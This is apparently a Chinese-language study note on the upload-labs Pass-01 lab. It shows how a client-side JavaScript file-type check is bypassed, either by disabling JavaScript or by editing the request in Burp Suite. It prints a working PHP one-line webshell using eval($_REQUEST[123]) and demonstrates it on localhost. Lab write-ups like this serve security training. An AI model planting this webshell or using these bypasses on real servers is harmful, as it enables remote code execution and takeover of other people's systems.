```javascript
function checkFile() {
    var file = document.getElementsByName('upload_file')[0].value;
    if (file == null || file == "") {
        alert("请选择要上传的文件!");
        return false;
    }
    //定义允许上传的文件类型
    var allow_ext = ".jpg|.png|.gif";
    //提取上传文件的类型
    var ext_name = file.substring(file.lastIndexOf("."));
    //判断上传文件类型是否允许上传
    if (allow_ext.indexOf(ext_name + "|") == -1) {
        var errMsg = "该文件不允许上传，请上传" + allow_ext + "类型的文件,当前文件类型为：" + ext_name;
        alert(errMsg);
        return false;
    }
}
```
这段代码限制了文件上传的格式 不可以是php的 但是我们的一句话木马写在php文件中 需要上传php
#方法一
通过浏览器实现：
按F12可以在设置中设置禁用javascript 那么上面的这串代码就会失效 无法拦截php文件 接下来就可以上传一句话木马文件
`<?php eval($_REQUEST[123]);?>`
这段php代码就是一个一句话木马
**`eval()`**：PHP 高危函数，**把括号内的字符串当做 PHP 代码动态执行**，是一句话木马的核心执行函数
**`$_REQUEST[123]`**：PHP 超全局变量，可**同时接收 GET、POST、Cookie 三种方式**提交的名为`123`的参数值，把我们传入的代码送入 eval 执行。
上传这个木马文件之后 在页面点击该“图片”选择在新的标签页中打开
http://127.0.0.1/upload-labs/upload/1.php?123=phpinfo();
这个样子的打开 后面把参数加上就行
![upload-labs pass1 一句话木马测试成功](Pasted%20image%2020260701105356.png)
漏洞利用：[[中国蚁剑利用]]
#方法二
第二种是利用burpsuite进行抓包 改参数 将上传的jpg文件转成php文件
![[Pasted image 20260701110730.png]]
先上传写有一句话木马的图片
![[Pasted image 20260701110806.png]]
抓包后改参数 将1.jpg->1.php
![[Pasted image 20260701110944.png]]
放行即可 注入成功 利用蚁剑[[中国蚁剑利用]]
